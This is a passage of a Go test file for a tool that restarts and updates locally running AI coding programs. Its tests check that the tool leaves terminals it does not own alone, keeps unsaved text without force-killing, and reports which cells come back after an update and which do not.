				defer mu.Unlock()
				return append([]OwnedClaudeCell(nil), (*owned)...), nil
			},
		}, nil, false)

		plan := u.PrepareProgramUpdate("claude-code")
		if plan.OK || plan.Code != "cells_unnamed" {
			t.Fatalf("expected cells_unnamed when snapshot unreadable, got %+v", plan)
		}
	})

	// Subtest B: Running Claude Code terminal NOT owned by a4sx -> not_owned_by_a4sx
	t.Run("non_owned_terminal", func(t *testing.T) {
		scanner, _, _, cells, _ := makeFakeClaudeUpdateFixture(t)
		u := makeUpdateTestUI(t, scanner, ProgramsUpdateEnv{
			GOOS:               "windows",
			AvailableVersionFn: func(_ context.Context, _ ProgramLiveEntry) string { return "2.1.356" },
			OwnedProgramCells: func(_ context.Context, _ ProgramLiveEntry) ([]OwnedClaudeCell, error) {
				// Return empty owned list even though PIDs 4101/4102 are running!
				return nil, nil
			},
		}, *cells, true)

		plan := u.PrepareProgramUpdate("claude-code")
		if plan.OK || plan.Code != "not_owned_by_a4sx" {
			t.Fatalf("expected not_owned_by_a4sx for independent user terminal, got %+v", plan)
		}
	})
}

// Helper subprocess target for Test 9a (harmless throwaway OS sleep process).
func TestHelperThrowawaySleepProcess(t *testing.T) {
	if os.Getenv("A4SX_TEST_THROWAWAY_SLEEP") != "1" {
		return
	}
	time.Sleep(30 * time.Second)
}

// Test 9: the review's 2 trials using a harmless throwaway OS child process
// (NEVER touching Antigravity, Claude Code, or any real app):
//
//	(a) Real OS kernel PID+StartTime identity verification accepts matching (PID, StartTime)
//	    and rejects mismatched StartTime (PID reuse simulation).
//	(b) Simulated chat window with unsaved text that blocks polite close leaves unsaved text
//	    intact with 0 hard kills and returns still_running_needs_second_question.
func TestProgramsUpdateRealOSPIDReuseAndUnsavedCloseTrials(t *testing.T) {
	// Trial (a): Real OS kernel PID+StartTime identity check on a harmless throwaway child process.
	t.Run("real_os_kernel_pid_reuse_check", func(t *testing.T) {
		cmd := exec.Command(os.Args[0], "-test.run=^TestHelperThrowawaySleepProcess$")
		cmd.Env = append(os.Environ(), "A4SX_TEST_THROWAWAY_SLEEP=1")
		if err := cmd.Start(); err != nil {
			t.Fatalf("start throwaway child process: %v", err)
		}
		t.Cleanup(func() {
			if cmd.Process != nil {
				_ = cmd.Process.Kill()
				_, _ = cmd.Process.Wait()
			}
		})

		verifyRealOSChildPIDReuseForTest(t, cmd.Process.Pid)
	})

	// Trial (b): Simulated window with unsaved text blocks polite close -> 0 hard kills, unsaved text intact,
	// returns still_running_needs_second_question.
	t.Run("unsaved_text_blocks_polite_close", func(t *testing.T) {
		t.Setenv("A4SX_APP_PROGRAMS_LIVE", "1")
		t.Setenv("A4SX_APP_PROGRAMS_RESTART", "1")

		const wantUnsaved = "unsaved chat draft — must remain intact after graceful timeout"
		unsavedBuffer := wantUnsaved
		var politeCloseAttempted atomic.Int32
		var forceKillCalls atomic.Int32

		agyExe := `C:\Users\fake\AppData\Local\Programs\antigravity\Antigravity.exe`
		procs := []ProcSample{
			{
				PID:               7701,
				ParentPID:         1,
				OwnerID:           "S-1-5-21-1000",
				StartTimeUnixNano: 1700000007701,
				ExePath:           agyExe,
				MemoryBytes:       2 * 1024 * 1024 * 1024,
			},
		}
		scanner := NewProgramsLiveScanner(ProgramsLiveEnv{
			IsElevated:    func() bool { return false },
			GOOS:          "windows",
			LocalAppData:  `C:\Users\fake\AppData\Local`,
			CurrentUserID: func() string { return "S-1-5-21-1000" },
			ListProcesses: func(_ context.Context) ([]ProcSample, error) { return procs, nil },
			Stat: func(p string) (fs.FileInfo, error) {
				if strings.EqualFold(p, agyExe) {
					return fakeUpdateFileInfo{name: "Antigravity.exe"}, nil
				}
				return nil, os.ErrNotExist
			},
			ReadFile:       func(_ string) ([]byte, error) { return nil, os.ErrNotExist },
			ReadDir:        func(_ string) ([]fs.DirEntry, error) { return nil, os.ErrNotExist },
			ReadExeVersion: func(_ string) (string, error) { return "2.43.1", nil },
			IsWritable:     func(_ string) bool { return true },
			LookPath:       func(_ string) (string, error) { return "", os.ErrNotExist },
			ReadAppx:       func(_ context.Context, _ string) (ProgramMSIXInfo, bool, error) { return ProgramMSIXInfo{}, false, nil },
		})

		u := &UI{
			snap: &status.Snapshot{
				Cells: map[string]any{
					"cells": []map[string]any{
						{"name": "build-box", "harness": "antigravity", "state": "running", "busy": true},
					},
				},
			},
			programsLiveScannerFn: func() *ProgramsLiveScanner { return scanner },
			programsRestartEnvFn: func() ProgramsRestartEnv {
				return ProgramsRestartEnv{
					GOOS:          "windows",
					CurrentUserID: func() string { return "S-1-5-21-1000" },
					ListProcesses: func(_ context.Context) ([]ProcSample, error) { return procs, nil },
					GracefulCloseApp: func(_ context.Context, _ restartTargetProc) error {
						// Window has unsaved text: polite close prompts user and refuses to exit!
						politeCloseAttempted.Add(1)
						return nil
					},
					ForceEndProc: func(_ context.Context, _ restartTargetProc) error {
						forceKillCalls.Add(1)
						unsavedBuffer = "" // would lose unsaved text!
						return nil
					},
					GracefulTimeout: 25 * time.Millisecond,
					PollInterval:    5 * time.Millisecond,
				}
			},
		}

		plan := u.PrepareProgramRestart("antigravity")
		if !plan.OK {
			t.Fatalf("PrepareProgramRestart failed: %+v", plan)
		}
		res := u.ExecuteProgramRestart(plan.PlanID, true)
		if res.OK || res.Code != "still_running_needs_second_question" || !res.NeedsSecondQuestion || res.ForcePlanID == "" {
			t.Fatalf("expected still_running_needs_second_question, got %+v", res)
		}
		if politeCloseAttempted.Load() != 1 {
			t.Fatalf("expected 1 polite close attempt, got %d", politeCloseAttempted.Load())
		}
		if forceKillCalls.Load() != 0 {
			t.Fatalf("expected 0 hard kills on graceful timeout, got %d", forceKillCalls.Load())
		}
		if unsavedBuffer != wantUnsaved {
			t.Fatalf("unsaved text was lost: got %q, want %q", unsavedBuffer, wantUnsaved)
		}
	})
}

// Test 10: Frontend syntax check & standalone Node Update modal contracts + zero "coming soon".
func TestProgramsUpdateFrontendModalContracts(t *testing.T) {
	jsRaw, err := assetsFS.ReadFile("assets/programs_live.js")
	if err != nil {
		t.Fatalf("read assets/programs_live.js: %v", err)
	}
	if strings.Contains(strings.ToLower(string(jsRaw)), "coming soon") {
		t.Fatal("assets/programs_live.js must not contain 'coming soon'")
	}
	copyRaw, err := assetsFS.ReadFile("assets/programs_update_copy.json")
	if err != nil {
		t.Fatalf("read assets/programs_update_copy.json: %v", err)
	}
	if strings.Contains(strings.ToLower(string(copyRaw)), "coming soon") {
		t.Fatal("assets/programs_update_copy.json must not contain 'coming soon'")
	}
	if !strings.Contains(string(copyRaw), "2026-12-29-programs") {
		t.Fatal("assets/programs_update_copy.json must carry approval id 2026-12-29-programs")
	}

	nodeBin, err := exec.LookPath("node")
	if err != nil {
		t.Skip("node not in PATH")
	}

	// Syntax check assets/programs_live.js
	chk := exec.Command(nodeBin, "--check", filepath.Join("assets", "programs_live.js"))
	if out, err := chk.CombinedOutput(); err != nil {
		t.Fatalf("node --check assets/programs_live.js failed: %v\n%s", err, string(out))
	}

	// Behavioral tests for Part 1, Part 2, and Part 3 JS contracts!
	for _, script := range []string{
		filepath.Join("testdata", "programs_live_test.js"),
		filepath.Join("testdata", "programs_restart_test.js"),
		filepath.Join("testdata", "programs_update_test.js"),
	} {
		run := exec.Command(nodeBin, script)
		if out, err := run.CombinedOutput(); err != nil {
			t.Fatalf("node %s failed: %v\n%s", script, err, string(out))
		}
	}
}

// Test 11 (Fix #3): ccattach user-opened terminal chats MUST NEVER be treated as a4sx-owned!
func TestProgramsUpdateNeverEndsCCAttachUserChats(t *testing.T) {
	// Static guard: neither programs_restart.go nor programs_update.go may import ccattach!
	for _, fname := range []string{"programs_restart.go", "programs_update.go", "programs_update_rpc.go"} {
		raw, err := os.ReadFile(fname)
		if err != nil {
			t.Fatalf("read %s: %v", fname, err)
		}
		if strings.Contains(string(raw), "internal/ccattach") {
			t.Fatalf("%s MUST NOT import internal/ccattach (ccattach is for user-opened terminals!)", fname)
		}
	}

	// Behavioral proof: even if a real ccattach sessions/bindings state exists on disk for
	// PID 4101 & 4102 (user opened Claude Code in their own terminal and attached it),
	// PrepareProgramUpdate with default OwnedProgramCells MUST refuse with not_owned_by_a4sx!
	stateHome := t.TempDir()
	t.Setenv("A4SX_STATE_HOME", stateHome)
	t.Setenv("AGENT_MDX_STATE_DIR", stateHome)
	ccDir := filepath.Join(stateHome, "a4sx", "claude-attach")
	if err := os.MkdirAll(ccDir, 0o700); err != nil {
		t.Fatal(err)
	}
	sessionsJSON := `{"v":1,"regs":[{"pid":4101,"start":1700000000111,"sid":"11111111-2222-3333-4444-555555555551","cwd":"C:\\fake\\build"}]}`
	bindingsJSON := `{"v":1,"sessions":{"11111111-2222-3333-4444-555555555551":{"harness":"claude-code","cell_name":"build-box","instance_id":"ins_user_term","cwd":"C:\\fake\\build"}}}`
	if err := os.WriteFile(filepath.Join(ccDir, "sessions.json"), []byte(sessionsJSON), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(ccDir, "bindings.json"), []byte(bindingsJSON), 0o600); err != nil {
		t.Fatal(err)
	}

	scanner, _, _, cells, _ := makeFakeClaudeUpdateFixture(t)
	// Leave OwnedProgramCells nil so the real defaultOwnedA4sxCells runs!
	u := makeUpdateTestUI(t, scanner, ProgramsUpdateEnv{
		GOOS:               "windows",
		AvailableVersionFn: func(_ context.Context, _ ProgramLiveEntry) string { return "2.1.356" },
	}, *cells, true)

	plan := u.PrepareProgramUpdate("claude-code")
	if plan.OK || plan.Code != "not_owned_by_a4sx" {
		t.Fatalf("ccattach user-opened terminal MUST be refused with not_owned_by_a4sx, got %+v", plan)
	}

	// Contrast: when a4sx ITSELF launched those PIDs (registered in u.launchedCellPIDs), Prepare succeeds!
	u.launchedCellPIDs = map[int]OwnedClaudeCell{
		4101: {
			CellName:          "build-box",
			Harness:           "claude-code",
			PID:               4101,
			StartTimeUnixNano: 1700000000111,
			SessionID:         "11111111-2222-3333-4444-555555555551",
			Cwd:               `C:\fake\build`,
			Busy:              true,
		},
		4102: {
			CellName:          "docs-bot",
			Harness:           "claude-code",
			PID:               4102,
			StartTimeUnixNano: 1700000000222,
			SessionID:         "11111111-2222-3333-4444-555555555552",
			Cwd:               `C:\fake\docs`,
			Busy:              true,
		},
	}
	planOwned := u.PrepareProgramUpdate("claude-code")
	if !planOwned.OK || planOwned.Code != "ready" {
		t.Fatalf("a4sx-launched cells in launchedCellPIDs should be accepted, got %+v", planOwned)
	}
}

// Test 12 (Fix #2 + Fix #4): Update restores cells via real Open again (NEVER detached `--resume`)
// and reports BOTH restored and missing cells when cell 2 of 3 fails to come back!
func TestProgramsUpdateUsesOpenAgainAndReportsPartialRecovery(t *testing.T) {
	// Static guard: defaultRecoverUpdatedCell must NEVER spawn detached `--resume`!
	updRaw, err := os.ReadFile("programs_update.go")
	if err != nil {
		t.Fatalf("read programs_update.go: %v", err)
	}
	if strings.Contains(string(updRaw), `"--resume"`) {
		t.Fatal("programs_update.go MUST NOT spawn detached `--resume` processes")
	}

	// Subtest A: Fail closed when no openagain launcher is configured!
	t.Run("fail_closed_without_openagain_launcher", func(t *testing.T) {
		u := &UI{}
		err := u.relaunchCellViaOpenAgain(context.Background(), ProgramUpdateCellRecord{
			CellName:   "build-box",
			Harness:    "claude-code",
			SessionID:  "11111111-2222-3333-4444-555555555551",
			Cwd:        `C:\fake\build`,
			BinaryPath: `C:\fake\claude.exe`,
		})
		if !errors.Is(err, errOpenAgainUnavailable) {
			t.Fatalf("expected errOpenAgainUnavailable when no openagain path exists, got %v", err)
		}
	})

	// Subtest B: 3 cells stopped -> openAgainLauncher restores cell 1 ("build-box"),
	// fails on cell 2 ("docs-bot") and cell 3 ("studio-runner") ->
	// OK=false, Code="partial_recovery", journal KEPT, BOTH restored and missing named!
	t.Run("openagain_partial_recovery_names_both", func(t *testing.T) {
		var mu sync.Mutex
		claudePath := `C:\Users\fake\AppData\Local\Microsoft\WinGet\Packages\Anthropic.ClaudeCode\claude.exe`
		procs := []ProcSample{
			{PID: 6101, ParentPID: 1, OwnerID: "S-1-5-21-1000", StartTimeUnixNano: 1700000006101, ExePath: claudePath, MemoryBytes: 150 * 1024 * 1024},
			{PID: 6102, ParentPID: 1, OwnerID: "S-1-5-21-1000", StartTimeUnixNano: 1700000006102, ExePath: claudePath, MemoryBytes: 150 * 1024 * 1024},
			{PID: 6103, ParentPID: 1, OwnerID: "S-1-5-21-1000", StartTimeUnixNano: 1700000006103, ExePath: claudePath, MemoryBytes: 150 * 1024 * 1024},
		}
		liveCells := []ProgramLiveCell{
			{Name: "build-box", Harness: "claude-code", State: "running", Busy: true},
			{Name: "docs-bot", Harness: "claude-code", State: "running", Busy: true},
			{Name: "studio-runner", Harness: "claude-code", State: "running", Busy: true},
		}
		scanner := NewProgramsLiveScanner(ProgramsLiveEnv{
			IsElevated:    func() bool { return false },
			GOOS:          "windows",
			HomeDir:       `C:\Users\fake`,
			LocalAppData:  `C:\Users\fake\AppData\Local`,
			CurrentUserID: func() string { return "S-1-5-21-1000" },
			ListProcesses: func(context.Context) ([]ProcSample, error) {
				mu.Lock()
				defer mu.Unlock()
				return append([]ProcSample(nil), procs...), nil
			},
			LookPath: func(name string) (string, error) {
				if name == "claude" {
					return claudePath, nil
				}
				return "", os.ErrNotExist
			},
			EvalSymlinks: func(p string) (string, error) { return p, nil },
			Stat: func(p string) (fs.FileInfo, error) {
				if strings.EqualFold(p, claudePath) {
					return fakeUpdateFileInfo{name: "claude.exe"}, nil
				}
				return nil, os.ErrNotExist
			},
			ReadFile:   func(string) ([]byte, error) { return nil, os.ErrNotExist },
			ReadDir:    func(string) ([]fs.DirEntry, error) { return nil, os.ErrNotExist },
			IsWritable: func(string) bool { return true },
			RunCommand: func(_ context.Context, _ string, args ...string) ([]byte, error) {
				if len(args) == 1 && args[0] == "--version" {
					return []byte("2.1.332 (Claude Code)\n"), nil
				}
				return nil, errors.New("unexpected")
			},
			ReadAppx: func(context.Context, string) (ProgramMSIXInfo, bool, error) {
				return ProgramMSIXInfo{}, false, nil
			},
		})

		journalPath := filepath.Join(t.TempDir(), programsUpdateJournalFilename)
		openAgainCalledFor := []string{}

		u := makeUpdateTestUI(t, scanner, ProgramsUpdateEnv{
			GOOS:               "windows",
			JournalPath:        journalPath,
			AvailableVersionFn: func(context.Context, ProgramLiveEntry) string { return "2.1.356" },
			GracefulCloseCell: func(_ context.Context, target restartTargetProc) error {
				mu.Lock()
				var keep []ProcSample
				for _, p := range procs {
					if p.PID != target.PID {
						keep = append(keep, p)
					}
				}
				procs = keep
				liveCells = nil
				mu.Unlock()
				return nil
			},
			RunUpdater: func(context.Context, string, ...string) ([]byte, error) {
				return []byte("Successfully updated to 2.1.356\n"), nil
			},
			MeasureVersion:        func(context.Context, ProgramLiveEntry) string { return "2.1.356" },
			PollInterval:          5 * time.Millisecond,
			VerifyRecoveryTimeout: 50 * time.Millisecond,
			VerifyPollInterval:    10 * time.Millisecond,
			// Leave RecoverCell nil so UI wires u.relaunchCellViaOpenAgain -> u.openAgainLauncher!
		}, nil, false)

		u.launchedCellPIDs = map[int]OwnedClaudeCell{
			6101: {CellName: "build-box", Harness: "claude-code", PID: 6101, StartTimeUnixNano: 1700000006101, Cwd: `C:\fake\build`, Busy: true},
			6102: {CellName: "docs-bot", Harness: "claude-code", PID: 6102, StartTimeUnixNano: 1700000006102, Cwd: `C:\fake\docs`, Busy: true},
			6103: {CellName: "studio-runner", Harness: "claude-code", PID: 6103, StartTimeUnixNano: 1700000006103, Cwd: `C:\fake\studio`, Busy: true},
		}
		u.programsLiveCellsFn = func(context.Context) ([]ProgramLiveCell, bool) {
			mu.Lock()
			defer mu.Unlock()
			return append([]ProgramLiveCell(nil), liveCells...), true
		}
		u.openAgainLauncher = func(_ context.Context, cell ProgramUpdateCellRecord) error {
			mu.Lock()
			openAgainCalledFor = append(openAgainCalledFor, cell.CellName)
			if cell.CellName == "build-box" {
				// Only build-box comes back with a new live process and live cell!
				procs = append(procs, ProcSample{
					PID:               7101,
					ParentPID:         1,
					OwnerID:           "S-1-5-21-1000",
					StartTimeUnixNano: 1700000097101,
					ExePath:           claudePath,
					MemoryBytes:       180 * 1024 * 1024,
				})
				liveCells = append(liveCells, ProgramLiveCell{
					Name: "build-box", Harness: "claude-code", State: "running", Busy: true,
				})
				mu.Unlock()
				return nil
			}
			mu.Unlock()
			return errors.New("terminal_failed")
		}

		plan := u.PrepareProgramUpdate("claude-code")
		if !plan.OK {
			t.Fatalf("PrepareProgramUpdate failed: %+v", plan)
		}

		res := u.ExecuteProgramUpdate(plan.UpdatePlanID, true)
		if res.OK || res.Code != "partial_recovery" || res.CellsRestored {
			t.Fatalf("expected OK=false Code=partial_recovery CellsRestored=false, got %+v", res)
		}
		if !res.NewProcessAlive {
			t.Fatalf("expected NewProcessAlive=true since build-box restarted, got %+v", res)
		}
		if strings.Join(openAgainCalledFor, ",") != "build-box,docs-bot,studio-runner" {
			t.Fatalf("expected openAgainLauncher called in sorted order for all 3 cells, got %v", openAgainCalledFor)
		}
		if strings.Join(res.RestoredCells, ",") != "build-box" {
			t.Fatalf("RestoredCells = %v, want [build-box]", res.RestoredCells)
		}
		if strings.Join(res.MissingCells, ",") != "docs-bot,studio-runner" {
			t.Fatalf("MissingCells = %v, want [docs-bot studio-runner]", res.MissingCells)
		}
		for _, mustMention := range []string{"build-box", "docs-bot", "studio-runner"} {
			if !strings.Contains(res.Summary, mustMention) {
				t.Fatalf("Summary must name %q, got %q", mustMention, res.Summary)
			}
		}

		// Recovery journal MUST still exist on disk because 2 cells didn't come back!
		if _, err := os.Stat(journalPath); err != nil {
			t.Fatalf("recovery journal must be kept when cells are missing, stat err=%v", err)
		}
	})
}
